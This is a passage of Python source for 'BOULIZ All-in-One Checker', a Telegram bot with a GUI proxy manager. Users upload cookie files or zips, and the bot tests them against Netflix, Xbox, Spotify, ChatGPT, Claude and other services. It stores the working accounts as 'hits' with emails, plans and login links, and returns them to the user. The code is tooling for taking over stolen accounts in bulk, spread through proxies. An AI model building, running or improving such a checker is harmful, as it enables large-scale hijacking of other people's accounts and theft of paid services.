        QMessageBox.information(self, "Telegram Saved", "Telegram bot hit sender settings saved.")

    def _save_threads_setting(self):
        cfg = load_config()
        cfg["threads"] = int(self.threads_spin.value())
        save_config(cfg)
        self.config_data = cfg
        QMessageBox.information(self, "Threads Saved", f"Worker thread count set to {cfg['threads']}.")

    def _import_proxy_file(self):
        file_path, _ = QFileDialog.getOpenFileName(self, "Import Proxy List", "", "Text Files (*.txt);;All Files (*.*)")
        if not file_path:
            return
        self.proxy_path_input.setText(file_path)
        cfg = load_config()
        cfg["proxy_path"] = file_path
        cfg["proxy_type"] = self.proxy_type_combo.currentText()
        cfg["proxy_enabled"] = True
        self.proxy_enabled_cb.setChecked(True)
        save_config(cfg)
        self.config_data = cfg
        raw_list = read_raw_proxy_file(file_path, cfg["proxy_type"])
        self.proxy_status_lbl.setText(f"Imported {len(raw_list)} proxies from {os.path.basename(file_path)} â€” run Check & Keep Valid to filter.")

    def _run_proxy_validation(self):
        cfg = load_config()
        ptype = self.proxy_type_combo.currentText()
        px_path = self.proxy_path_input.text().strip() or "proxy.txt"
        cfg["proxy_type"] = ptype
        cfg["proxy_path"] = px_path
        cfg["proxy_enabled"] = bool(self.proxy_enabled_cb.isChecked())
        save_config(cfg)
        raw_proxies = read_raw_proxy_file(px_path, ptype)
        if not raw_proxies:
            QMessageBox.warning(self, "No Proxies", f"No proxies found in '{px_path}'.")
            return
        self.btn_check_px.setEnabled(False)
        self.btn_check_px.setText("CHECKING...")
        self.proxy_status_lbl.setText(f"Testing 0 / {len(raw_proxies)} proxies...")
        self.proxy_worker = ProxyCheckWorker(raw_proxies, workers=max(8, int(self.threads_spin.value())))
        self.proxy_worker.progress_signal.connect(self._on_proxy_progress)
        self.proxy_worker.finished_signal.connect(self._on_proxy_validated)
        self.proxy_worker.start()

    def _on_proxy_progress(self, done: int, total: int, valid_n: int, invalid_n: int):
        self.proxy_status_lbl.setText(f"Checking {done}/{total} â€” Valid: {valid_n} | Invalid (excluded): {invalid_n}")

    def _on_proxy_validated(self, valids: list[str], invalids: list[str]):
        self.btn_check_px.setEnabled(True)
        self.btn_check_px.setText("Check & Keep Valid")
        cfg = load_config()
        cfg["valid_proxies"] = valids
        cfg["proxy_enabled"] = bool(self.proxy_enabled_cb.isChecked())
        save_config(cfg)
        self.config_data = cfg
        valid_path = os.path.join("Results", "valid_proxies.txt")
        os.makedirs("Results", exist_ok=True)
        with open(valid_path, "w", encoding="utf-8") as f:
            f.write("\n".join(valids) + ("\n" if valids else ""))
        self.proxy_status_lbl.setText(f"Valid Proxies Active: {len(valids)} | Invalid Excluded: {len(invalids)} (saved to Results/valid_proxies.txt)")

    def mousePressEvent(self, event):
        if event.button() == Qt.LeftButton:
            self.drag_origin = event.globalPosition().toPoint()

    def mouseMoveEvent(self, event):
        if event.buttons() == Qt.LeftButton:
            delta = event.globalPosition().toPoint() - self.drag_origin
            self.move(self.pos() + delta)
            self.drag_origin = event.globalPosition().toPoint()


def main():
    app = QApplication(sys.argv)
    window = DashboardWindow()
    window.showNormal()
    window.resize(DashboardWindow.TARGET_WIDTH, DashboardWindow.TARGET_HEIGHT)
    sys.exit(app.exec())

# ======================================================================
# END ORIGINAL CHECKING SOURCE
# ======================================================================


# ======================================================================
# BOT LAYER
# ======================================================================
load_dotenv()

BOT_TOKEN = os.getenv("BOT_TOKEN", "").strip()
ALLOWED_USER_IDS = {int(x) for x in re.findall(r"-?\d+", os.getenv("ALLOWED_USER_IDS", ""))}
THREADS = max(1, min(200, int(os.getenv("THREADS", "20") or 20)))
MAX_UPLOAD_MB = int(os.getenv("MAX_UPLOAD_MB", "20") or 20)
MAX_UNZIP_MB = int(os.getenv("MAX_UNZIP_MB", "300") or 300)
MAX_ARCHIVE_FILES = int(os.getenv("MAX_ARCHIVE_FILES", "4000") or 4000)
MAX_QUEUE = int(os.getenv("MAX_QUEUE", "25") or 25)
JOB_TTL_HOURS = float(os.getenv("JOB_TTL_HOURS", "6") or 6)
JOBS_DIR = os.getenv("JOBS_DIR", "jobs").strip() or "jobs"
STORE_DIR = os.getenv("STORE_DIR", "store").strip() or "store"
HITS_PAGE_SIZE = max(3, min(20, int(os.getenv("HITS_PAGE_SIZE", "8") or 8)))
PORT = os.getenv("PORT") or "8080"
MAX_RESTARTS = int(os.getenv("MAX_RESTARTS", "50") or 50)

DB_PATH = os.path.join(STORE_DIR, "hits.db")
COOKIE_EXTS = (".txt", ".json")

SERVICES = {
    "xbox": ("Xbox & Minecraft", "Xbox & Minecraft", run_full_xbox_checker),
    "fortnite": ("Fortnite", "Fortnite", run_full_fortnite_checker),
    "netflix": ("Netflix", "Netflix", run_full_netflix_checker),
    "claude": ("Claude", "Claude", run_full_claude_checker),
    "spotify": ("Spotify", "Spotify", run_spotify_checker),
    "prime": ("Prime Video", "Prime Video", run_full_prime_checker),
    "youtube": ("YouTube", "YouTube", run_full_youtube_checker),
    "chatgpt": ("ChatGPT", "ChatGPT", run_full_chatgpt_checker),
}

COMMANDS = [
    ("start", "Welcome"),
    ("help", "Usage"),
    ("hits", "Browse stored hits"),
    ("stop", "Stop the running job"),
    ("ping", "Latency and runtime check"),
    ("status", "Queue and job status"),
    ("id", "Show your user ID"),
]

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(name)s | %(message)s")
logging.getLogger("httpx").setLevel(logging.WARNING)
log = logging.getLogger("bouliz")

APP = None
LOOP = None
BASE_CONFIG = None
WORKER = None
WORKER_STARTED = False
STARTED_AT = time.time()
JOB_QUEUE = queue.Queue() if False else __import__("queue").Queue()
JOBS = {}
JOBS_LOCK = threading.Lock()


def _log_uncaught(exc_type, exc, tb):
    log.critical("UNCAUGHT", exc_info=(exc_type, exc, tb))


sys.excepthook = _log_uncaught
threading.excepthook = lambda a: log.critical(
    "THREAD CRASH %s", getattr(a.thread, "name", "?"),
    exc_info=(a.exc_type, a.exc_value, a.exc_traceback))


def esc(text) -> str:
    return str(text).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


def authorized(update) -> bool:
    return not ALLOWED_USER_IDS or bool(update.effective_user and update.effective_user.id in ALLOWED_USER_IDS)


def _run(coro):
    return asyncio.run_coroutine_threadsafe(coro, LOOP)


def send_text(chat_id: int, text: str) -> None:
    try:
        _run(APP.bot.send_message(chat_id, text, parse_mode=ParseMode.HTML,
                                  link_preview_options=LinkPreviewOptions(is_disabled=True))).result(timeout=90)
    except Exception as exc:
        log.warning("send_text failed: %s", exc)


def send_document(chat_id: int, path: str, caption: str = "") -> bool:
    try:
        with open(path, "rb") as handle:
            _run(APP.bot.send_document(chat_id, document=handle, filename=os.path.basename(path),
                                       caption=caption[:1000], parse_mode=ParseMode.HTML)).result(timeout=300)
        return True
    except Exception as exc:
        log.warning("send_document failed: %s", exc)
        return False


# ----------------------------------------------------------------------
# Store
# ----------------------------------------------------------------------
def db():
    conn = sqlite3.connect(DB_PATH, timeout=20)
    conn.row_factory = sqlite3.Row
    return conn


def db_one(sql, args=()):
    try:
        with db() as conn:
            return conn.execute(sql, args).fetchone()
    except Exception as exc:
        log.warning("db_one failed: %s", exc)
        return None


def db_all(sql, args=()):
    try:
        with db() as conn:
            return conn.execute(sql, args).fetchall()
    except Exception as exc:
        log.warning("db_all failed: %s", exc)
        return []


def init_store():
    os.makedirs(STORE_DIR, exist_ok=True)
    with db() as conn:
        conn.execute("""CREATE TABLE IF NOT EXISTS hits (
            id INTEGER PRIMARY KEY AUTOINCREMENT, job_id TEXT, user_id INTEGER,
            service TEXT, category TEXT, email TEXT, label TEXT, path TEXT,
            size INTEGER, created REAL)""")
        for index, col in (("idx_hits_service", "service"), ("idx_hits_cat", "category"),
                           ("idx_hits_email", "email"), ("idx_hits_created", "created")):
            conn.execute(f"CREATE INDEX IF NOT EXISTS {index} ON hits({col})")


def slugify(value: str, fallback: str = "unknown") -> str:
    return (re.sub(r"[^\w.\- ]+", "_", str(value or "")).strip().replace(" ", "_")[:60]) or fallback


def known_pairs() -> set:
    return {(f"{r['service']}|{(r['email'] or '').lower()}") for r in db_all("SELECT service, email FROM hits")}


EMAIL_RE = re.compile(r"^Email\s*:\s*(\S+@\S+)", re.MULTILINE)


def ingest_hits(capture_dir: str, job_id: str, user_id: int, service: str, seen: set) -> int:
    """Index capture files, skipping duplicates. Returns stored count."""
    stored = 0
    for cur, _dirs, files in os.walk(capture_dir):
        category = os.path.basename(cur) if cur != capture_dir else "Standard"
        for name in files:
            if not name.lower().endswith(".txt") or name.startswith("All_"):
                continue
            src = os.path.join(cur, name)
            try:
                with open(src, "r", encoding="utf-8", errors="ignore") as fh:
                    body = fh.read(2000)
            except Exception:
                body = ""
            match = EMAIL_RE.search(body)
            email = (match.group(1) if match else name).lower()
            key = f"{service}|{email}"
            with HOOK_LOCK:
                if key in seen:
                    try:
                        os.remove(src)
                    except OSError:
                        pass
                    continue
                seen.add(key)
            dest_dir = os.path.join(STORE_DIR, service, slugify(category))
            os.makedirs(dest_dir, exist_ok=True)
            dest = os.path.join(dest_dir, f"{uuid.uuid4().hex[:10]}_{slugify(name, 'hit.txt')}")
            try:
                shutil.copy2(src, dest)
            except Exception:
                dest = src
            try:
                with db() as conn:
                    conn.execute(
                        "INSERT INTO hits (job_id,user_id,service,category,email,label,path,size,created)"
                        " VALUES (?,?,?,?,?,?,?,?,?)",
                        (job_id, user_id, service, category, email, name, dest,
                         os.path.getsize(dest) if os.path.exists(dest) else 0, time.time()))
                stored += 1
            except Exception as exc:
                log.warning("store insert failed: %s", exc)
    return stored


HOOK_LOCK = threading.Lock()


# ----------------------------------------------------------------------
# Filesystem helpers
# ----------------------------------------------------------------------
def safe_extract(zip_path: str, dest: str) -> int:
    dest_real = os.path.realpath(dest)
    written, budget = 0, MAX_UNZIP_MB * 1024 * 1024
    with zipfile.ZipFile(zip_path) as zf:
        members = [m for m in zf.infolist() if not m.is_dir()]
        if len(members) > MAX_ARCHIVE_FILES:
            raise ValueError(f"{len(members)} files, limit {MAX_ARCHIVE_FILES}")
        for member in members:
            name = member.filename.replace("\\", "/").lstrip("/")
            if not name or name.startswith("__MACOSX/"):
                continue
            target = os.path.realpath(os.path.join(dest, name))
            if not (target == dest_real or target.startswith(dest_real + os.sep)):
                continue
            budget -= member.file_size
            if budget < 0:
                raise ValueError(f"exceeds {MAX_UNZIP_MB} MB")
            os.makedirs(os.path.dirname(target), exist_ok=True)
            try:
                with zf.open(member) as src, open(target, "wb") as out:
                    shutil.copyfileobj(src, out)
                written += 1
            except Exception as exc:
                log.warning("skip %s: %s", member.filename, exc)
    return written


def collect_cookie_files(raw_dir: str, input_dir: str) -> int:
    found = 0
    for cur, _d, files in os.walk(raw_dir):
        for name in files:
            if not name.lower().endswith(COOKIE_EXTS):
                continue
            dst = os.path.join(input_dir, name)
            base, ext = os.path.splitext(name)
            n = 1
            while os.path.exists(dst):
                dst = os.path.join(input_dir, f"{base}_{n}{ext}")
                n += 1
            try:
                shutil.move(os.path.join(cur, name), dst)
                found += 1
            except Exception:
                pass
    return found


def zip_dir(src: str, dest: str) -> None:
    with zipfile.ZipFile(dest, "w", zipfile.ZIP_DEFLATED) as zf:
        for cur, _d, files in os.walk(src):
            for name in files:
                path = os.path.join(cur, name)
                zf.write(path, os.path.relpath(path, os.path.dirname(src)))


def engine_config() -> dict:
    cfg = copy.deepcopy(DEFAULT_CONFIG)
    cfg["threads"] = THREADS
    cfg["user_tg_enabled"] = False
    return cfg


# ----------------------------------------------------------------------
# Job runner
# ----------------------------------------------------------------------
def run_job(job: dict) -> None:
    job_id, chat_id, user_id, service = job["id"], job["chat_id"], job["user_id"], job["service"]
    label, _key, engine = SERVICES[service]
    job_dir = os.path.abspath(os.path.join(JOBS_DIR, job_id))
    input_dir = os.path.join(job_dir, "input")
    results_root = os.path.abspath("Results")
    seen = known_pairs()
    stats = {"Hits": 0, "Bad": 0}
    logs: list = []

    def log_fn(text: str) -> None:
        if text and text.strip():
            logs.append(text.strip())

    def stats_fn(new_stats: dict) -> None:
        stats.clear()
        stats.update(new_stats)

    with JOBS_LOCK:
        job["state"] = "running"
        job["started"] = time.time()

    try:
        if not os.path.isdir(input_dir) or not any(os.scandir(input_dir)):
            send_text(chat_id, "No input files.")
            job["state"] = "failed"
            return

        send_text(chat_id, f"Checking <b>{esc(label)}</b> — {THREADS} threads. /stop to abort.")
        before = set(os.listdir(results_root)) if os.path.isdir(results_root) else set()

        def runner():
            engine(input_dir, THREADS, engine_config(), job["stop_event"], log_fn, stats_fn)

        thread = threading.Thread(target=runner, daemon=True)
        thread.start()

        last_flush = time.time()
        while thread.is_alive():
            thread.join(timeout=1.0)
            if logs and time.time() - last_flush > 2.5:
                chunk = "\n".join(logs[-14:])[-3500:]
                send_text(chat_id, f"<code>{esc(chunk)}</code>")
                last_flush = time.time()
        thread.join()

        after = set(os.listdir(results_root)) if os.path.isdir(results_root) else set()
        new_dirs = [d for d in after - before if "Captures_" in d]
        capture_dir = os.path.join(results_root, new_dirs[0]) if new_dirs else None

        stored = 0
        if capture_dir and os.path.isdir(capture_dir):
            stored = ingest_hits(capture_dir, job_id, user_id, service, seen)

        summary = [f"<b>Finished</b> — {esc(label)}"]
        if stats:
            summary.append(" • ".join(f"{esc(k)}: {v}" for k, v in stats.items() if isinstance(v, int)))
        summary.append(f"Stored: <b>{stored}</b>")
        send_text(chat_id, "\n".join(summary))

        if capture_dir and stored:
            archive = os.path.join(job_dir, f"{service}_{int(time.time())}.zip")
            zip_dir(capture_dir, archive)
            send_document(chat_id, archive, caption=f"{stored} hit(s) — {label}")
            send_text(chat_id, "Browse stored hits with /hits")

        job["state"] = "done"
    except Exception as exc:
        log.exception("job crashed")
        job["state"] = "failed"
        send_text(chat_id, f"Job crashed: <code>{esc(exc)}</code>")
    finally:
        job["finished"] = time.time()
        with JOBS_LOCK:
            try:
                os.remove(job["path"])
            except OSError:
                pass


def worker_loop() -> None:
    while True:
        job = JOB_QUEUE.get()
        try:
            if job is None:
                return
            run_job(job)
        except Exception:
            log.exception("worker error")
        finally:
            JOB_QUEUE.task_done()


def janitor_loop() -> None:
    while True:
        time.sleep(600)
        cutoff = time.time() - JOB_TTL_HOURS * 3600
        try:
            for name in os.listdir(JOBS_DIR):
                path = os.path.join(JOBS_DIR, name)
                if os.path.isdir(path) and os.path.getmtime(path) < cutoff:
                    shutil.rmtree(path, ignore_errors=True)
            for name in os.listdir("Results") if os.path.isdir("Results") else []:
                path = os.path.join("Results", name)
                if os.path.isdir(path) and os.path.getmtime(path) < cutoff:
                    shutil.rmtree(path, ignore_errors=True)
        except Exception:
            pass


# ----------------------------------------------------------------------
# Handlers
# ----------------------------------------------------------------------
def service_keyboard(job_id: str, prefix: str = "svc") -> InlineKeyboardMarkup:
    keys = list(SERVICES)
    rows = []
    for i in range(0, len(keys), 2):
        row = [InlineKeyboardButton(SERVICES[k][0], callback_data=f"{prefix}:{job_id}:{k}") for k in keys[i:i + 2]]
        rows.append(row)
    return InlineKeyboardMarkup(rows)


async def cmd_start(update, _ctx) -> None:
    if not authorized(update):
        await update.message.reply_text("Not authorised.")
        return
    await update.message.reply_text(
        "<b>BOULIZ All-in-One Checker</b>\n\n"
        "Send a cookie file, JSON export, or a .zip, then pick the service.\n\n"
        f"Services: {', '.join(v[0] for v in SERVICES.values())}\n\n"
        "Bulk runs return a single zip. Duplicates are skipped. /hits to browse.",
        parse_mode=ParseMode.HTML)


async def cmd_help(update, _ctx) -> None:
    if not authorized(update):
        return
    await update.message.reply_text(
        "<b>Usage</b>\n"
        "1. Send files or a zip.\n"
        "2. Tap the service.\n"
        "3. Watch the log; results arrive as a zip.\n"
        "4. /hits opens the store.\n\n"
        f"Threads: <b>{THREADS}</b> • egress Singapore (direct)",
        parse_mode=ParseMode.HTML)


async def cmd_stop(update, _ctx) -> None:
    if not authorized(update):
        return
    uid = update.effective_user.id
    stopped = 0
    with JOBS_LOCK:
        for job in JOBS.values():
            if job["user_id"] == uid and job["state"] == "running":
                job["stop_event"].set()
                stopped += 1
    await update.message.reply_text(f"Stop signalled to {stopped} job(s)." if stopped else "Nothing running.")


async def cmd_ping(update, _ctx) -> None:
    if not authorized(update):
        return
    started = time.perf_counter()
    msg = await update.message.reply_text("…")
    tg_ms = (time.perf_counter() - started) * 1000
    t0 = time.perf_counter()
    db_one("SELECT 1")
    db_ms = (time.perf_counter() - t0) * 1000
    total = db_one("SELECT COUNT(*) c FROM hits")
    await msg.edit_text(
        f"<b>Pong</b>\ntelegram <code>{tg_ms:.0f} ms</code>\nsqlite <code>{db_ms:.1f} ms</code>\n"
        f"uptime <code>{timedelta(seconds=int(time.time() - STARTED_AT))}</code>\n"
        f"queue {JOB_QUEUE.qsize()} • worker {'alive' if WORKER and WORKER.is_alive() else 'dead'}\n"
        f"stored {total['c'] if total else 0}",
        parse_mode=ParseMode.HTML)


async def cmd_status(update, _ctx) -> None:
    if not authorized(update):
        return
    with JOBS_LOCK:
        running = sum(1 for j in JOBS.values() if j["state"] == "running")
        queued = sum(1 for j in JOBS.values() if j["state"] == "queued")
    total = db_one("SELECT COUNT(*) c FROM hits")
    await update.message.reply_text(
        f"queue {queued} • running {running}\nstored {total['c'] if total else 0}")


async def cmd_id(update, _ctx) -> None:
    await update.message.reply_text(f"<code>{update.effective_user.id}</code>", parse_mode=ParseMode.HTML)


def hits_menu() -> InlineKeyboardMarkup:
    rows = []
    services = db_all("SELECT service, COUNT(*) c FROM hits GROUP BY service ORDER BY c DESC")
    for row in services:
        name = SERVICES.get(row["service"], (row["service"],))[0]
        rows.append([InlineKeyboardButton(f"{name} ({row['c']})", callback_data=f"h:svc:0:{row['service']}")])
    total = db_one("SELECT COUNT(*) c FROM hits")
    if total and total["c"]:
        rows.append([InlineKeyboardButton("🗑 Clear store", callback_data="h:purge")])
    return InlineKeyboardMarkup(rows)


async def cmd_hits(update, _ctx) -> None:
    if not authorized(update):
        return
    total = db_one("SELECT COUNT(*) c FROM hits")
    if not total or not total["c"]:
        await update.message.reply_text("Store is empty.")
        return
    await update.message.reply_text(f"<b>Stored hits:</b> {total['c']}\nPick a service:",
                                    parse_mode=ParseMode.HTML, reply_markup=hits_menu())


def card(row) -> str:
    lines = [
        f"<b>{esc(SERVICES.get(row['service'], (row['service'],))[0])}</b>",
        f"📦 Category: {esc(row['category'])}",
        f"📧 Account: <code>{esc(row['email'])}</code>",
        f"🕒 {datetime.fromtimestamp(row['created']).strftime('%Y-%m-%d %H:%M')}",
    ]
    try:
        with open(row["path"], "r", encoding="utf-8", errors="ignore") as fh:
            body = fh.read(2500)
    except Exception:
        body = ""
    for key in ("Plan", "Country", "Gamertag", "Gamerscore", "Subscriptions", "Skins", "V-Bucks", "Region", "Channel", "Display Name"):
        m = re.search(rf"^{key}\s*:\s*(.+)$", body, re.MULTILINE)
        if m and m.group(1).strip() not in ("N/A", "None", ""):
            lines.append(f"• {key}: {esc(m.group(1).strip())}")
    buttons = []
    for key, label in (("PC Login URL", "🖥️ PC"), ("Phone Login URL", "📱 Phone"), ("Login Link", "🔗 Login")):
        m = re.search(rf"^{key}\s*:\s*(https?://\S+)$", body, re.MULTILINE)
        if m and "N/A" not in m.group(1):
            buttons.append(InlineKeyboardButton(label, url=m.group(1)))
    return "\n".join(lines), InlineKeyboardMarkup([buttons]) if buttons else None


async def cb_hits(update, ctx) -> None:
    query = update.callback_query
    if not query or not authorized(update):
        return
    await query.answer()
    data = query.data or ""

    if data == "h:noop":
        return
    if data == "h:menu":
        total = db_one("SELECT COUNT(*) c FROM hits")
        if not total or not total["c"]:
            await query.edit_message_text("Store is empty.")
            return
        await query.edit_message_text(f"<b>Stored:</b> {total['c']}", parse_mode=ParseMode.HTML, reply_markup=hits_menu())
        return
    if data == "h:purge":
        await query.edit_message_text("Delete everything?", reply_markup=InlineKeyboardMarkup([[
            InlineKeyboardButton("Yes", callback_data="h:purge:yes"),
            InlineKeyboardButton("Back", callback_data="h:menu")]]))
        return
    if data == "h:purge:yes":
        for row in db_all("SELECT path FROM hits"):
            try:
                os.remove(row["path"])
            except Exception:
                pass
        with db() as conn:
            conn.execute("DELETE FROM hits")
        await query.edit_message_text("Store wiped.")
        return

    if data.startswith("h:svc:"):
        _, _, page_raw, service = data.split(":", 3)
        page = max(0, int(page_raw or 0))
        cats = db_all("SELECT category, COUNT(*) c FROM hits WHERE service=? GROUP BY category ORDER BY c DESC", (service,))
        rows = [[InlineKeyboardButton(f"{r['category']} ({r['c']})", callback_data=f"h:cat:0:{service}|{r['category']}")] for r in cats]
        rows.append([InlineKeyboardButton("🕒 Latest", callback_data=f"h:list:0:{service}|-")])
        rows.append([InlineKeyboardButton("« Services", callback_data="h:menu")])
        name = SERVICES.get(service, (service,))[0]
        await query.edit_message_text(f"<b>{esc(name)}</b> — pick a category:",
                                      parse_mode=ParseMode.HTML, reply_markup=InlineKeyboardMarkup(rows))
        return

    if data.startswith(("h:cat:", "h:list:")):
        _, kind, page_raw, payload = data.split(":", 3)
        page = max(0, int(page_raw or 0))
        service, _, category = payload.partition("|")
        if kind == "cat" and category != "-":
            where, args = "service=? AND category=?", (service, category)
            title = f"{SERVICES.get(service, (service,))[0]} / {category}"
        else:
            where, args = "service=?", (service,)
            title = SERVICES.get(service, (service,))[0]
        total = db_one(f"SELECT COUNT(*) c FROM hits WHERE {where}", args)
        total = total["c"] if total else 0
        if not total:
            await query.edit_message_text("Nothing here.", reply_markup=hits_menu())
            return
        pages = max(1, (total + HITS_PAGE_SIZE - 1) // HITS_PAGE_SIZE)
        page = min(page, pages - 1)
        rows = db_all(f"SELECT * FROM hits WHERE {where} ORDER BY created DESC LIMIT ? OFFSET ?",
                      args + (HITS_PAGE_SIZE, page * HITS_PAGE_SIZE))
        keyboard = [[InlineKeyboardButton(r["email"][:58], callback_data=f"h:open:{r['id']}")] for r in rows]
        nav = []
        if page > 0:
            nav.append(InlineKeyboardButton("◀", callback_data=f"h:{kind}:{page - 1}:{payload}"))
        nav.append(InlineKeyboardButton(f"{page + 1}/{pages}", callback_data="h:noop"))
        if page + 1 < pages:
            nav.append(InlineKeyboardButton("▶", callback_data=f"h:{kind}:{page + 1}:{payload}"))
        keyboard.append(nav)
        keyboard.append([InlineKeyboardButton("« Back", callback_data=f"h:svc:0:{service}")])
        await query.edit_message_text(f"<b>{esc(title)}</b> — {total}\nTap an account.",
                                      parse_mode=ParseMode.HTML, reply_markup=InlineKeyboardMarkup(keyboard))
        return

    if data.startswith("h:open:"):
        row = db_one("SELECT * FROM hits WHERE id=?", (int(data.split(":")[2]),))
        if not row or not os.path.exists(row["path"]):
            await query.answer("Gone", show_alert=True)
            return
        text, keyboard = card(row)
        try:
            with open(row["path"], "rb") as fh:
                await ctx.bot.send_document(query.message.chat_id, document=fh,
                                            filename=os.path.basename(row["path"]).split("_", 1)[-1],
                                            caption=f"<code>{esc(row['email'])}</code>", parse_mode=ParseMode.HTML)
        except Exception as exc:
            await query.message.reply_text(f"Send failed: <code>{esc(exc)}</code>", parse_mode=ParseMode.HTML)
        await ctx.bot.send_message(query.message.chat_id, text, parse_mode=ParseMode.HTML,
                                   reply_markup=keyboard, link_preview_options=LinkPreviewOptions(is_disabled=True))


async def on_document(update, ctx) -> None:
    if not authorized(update):
        await update.message.reply_text("Not authorised.")
        return
    doc = update.message.document
    if not doc:
        return
    name = doc.file_name or "upload"
    ext = os.path.splitext(name)[1].lower()
    if ext not in COOKIE_EXTS + (".zip",):
        await update.message.reply_text("Only .txt, .json or .zip.")
        return
    if doc.file_size and doc.file_size > MAX_UPLOAD_MB * 1024 * 1024:
        await update.message.reply_text(f"Too big — {MAX_UPLOAD_MB} MB max.")
        return
    if JOB_QUEUE.qsize() >= MAX_QUEUE:
        await update.message.reply_text("Queue full.")
        return

    job_id = uuid.uuid4().hex
    job_dir = os.path.abspath(os.path.join(JOBS_DIR, job_id))
    raw_dir = os.path.join(job_dir, "raw")
    input_dir = os.path.join(job_dir, "input")
    os.makedirs(input_dir, exist_ok=True)
    dest = os.path.join(job_dir, re.sub(r"[^\w.\-]+", "_", name))

    await update.message.chat.send_action("upload_document")
    tg_file = await doc.get_file()
    await tg_file.download_to_drive(dest)

    count = 0
    if ext == ".zip":
        try:
            os.makedirs(raw_dir, exist_ok=True)
            safe_extract(dest, raw_dir)
            count = collect_cookie_files(raw_dir, input_dir)
            shutil.rmtree(raw_dir, ignore_errors=True)
        except Exception as exc:
            await update.message.reply_text(f"Bad archive: <code>{esc(exc)}</code>", parse_mode=ParseMode.HTML)
            return
    else:
        shutil.copy2(dest, os.path.join(input_dir, os.path.basename(dest)))
        count = 1

    if count == 0:
        await update.message.reply_text("No .txt/.json files inside.")
        return

    job = {"id": job_id, "user_id": update.effective_user.id, "chat_id": update.effective_chat.id,
           "path": dest, "service": None, "state": "queued", "stop_event": threading.Event()}
    with JOBS_LOCK:
        JOBS[job_id] = job

    await update.message.reply_text(
        f"<b>{count}</b> file(s) ready — pick the service:",
        parse_mode=ParseMode.HTML, reply_markup=service_keyboard(job_id))


async def cb_service(update, ctx) -> None:
    query = update.callback_query
    if not query or not authorized(update):
        return
    await query.answer()
    _, job_id, service = (query.data or "").split(":")
    with JOBS_LOCK:
        job = JOBS.get(job_id)
    if not job or job["service"]:
        await query.edit_message_text("Job gone or already started.")
        return
    job["service"] = service
    JOB_QUEUE.put(job)
    await query.edit_message_text(
        f"Queued <b>{esc(SERVICES[service][0])}</b> — position {JOB_QUEUE.qsize()}.",
        parse_mode=ParseMode.HTML)


async def post_init(app) -> None:
    global APP, LOOP, BASE_CONFIG, WORKER, WORKER_STARTED
    APP, LOOP = app, asyncio.get_running_loop()
    BASE_CONFIG = load_config()
    os.makedirs(JOBS_DIR, exist_ok=True)
    init_store()
    await app.bot.set_my_commands([BotCommand(c, d) for c, d in COMMANDS])
    me = await app.bot.get_me()
    log.info("running as @%s — cffi=%s crypto=%s tz=%s", me.username, HAS_CFFI, HAS_CRYPTO, os.environ.get("TZ"))
    if not WORKER_STARTED:
        WORKER = threading.Thread(target=worker_loop, name="bouliz-worker", daemon=True)
        WORKER.start()
        threading.Thread(target=janitor_loop, name="janitor", daemon=True).start()
        WORKER_STARTED = True


def start_health_server() -> None:
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            total = db_one("SELECT COUNT(*) c FROM hits")
            body = json.dumps({"ok": True, "uptime_s": int(time.time() - STARTED_AT),
                               "queue": JOB_QUEUE.qsize(), "stored": total["c"] if total else 0,
                               "worker": bool(WORKER and WORKER.is_alive())}).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *_a):
            pass

    def serve():
        try:
            HTTPServer(("0.0.0.0", int(PORT)), Handler).serve_forever()
        except Exception as exc:
            log.error("health failed: %s", exc)

    threading.Thread(target=serve, name="health", daemon=True).start()


def preflight() -> None:
    if not BOT_TOKEN:
        raise SystemExit("BOT_TOKEN empty.")
    if not re.fullmatch(r"\d+:[A-Za-z0-9_-]{30,}", BOT_TOKEN):
        raise SystemExit("BOT_TOKEN malformed.")
    try:
        me = requests.get(f"https://api.telegram.org/bot{BOT_TOKEN}/getMe", timeout=15).json()
    except Exception as exc:
        raise SystemExit(f"getMe failed: {exc}")
    if not me.get("ok"):
        raise SystemExit(f"token rejected: {me.get('description')}")


def build_app():
    app = (ApplicationBuilder().token(BOT_TOKEN).post_init(post_init).concurrent_updates(True)
           .read_timeout(30).write_timeout(30).connect_timeout(15).pool_timeout(5).build())
    for name, handler in (("start", cmd_start), ("help", cmd_help), ("hits", cmd_hits),
                          ("stop", cmd_stop), ("ping", cmd_ping), ("status", cmd_status),
                          ("id", cmd_id)):
        app.add_handler(CommandHandler(name, handler))
    app.add_handler(CallbackQueryHandler(cb_hits, pattern=r"^h:"))
    app.add_handler(CallbackQueryHandler(cb_service, pattern=r"^svc:"))
    app.add_handler(MessageHandler(filters.Document.ALL, on_document))
    return app


def bot_main() -> None:
    os.environ.setdefault("TZ", "Asia/Singapore")
    try:
        time.tzset()
    except Exception:
        pass
    log.info("boot threads=%s tz=%s", THREADS, os.environ.get("TZ"))
    preflight()
    start_health_server()
    attempt = 0
    while True:
        attempt += 1
        try:
            build_app().run_polling(allowed_updates=["message", "callback_query"], drop_pending_updates=True)
            return
        except KeyboardInterrupt:
            return
        except Exception:
            log.exception("polling crashed (%s/%s)", attempt, MAX_RESTARTS)
            if attempt >= MAX_RESTARTS:
                raise
            time.sleep(min(60, 5 * attempt))


if __name__ == "__main__":
    bot_main()
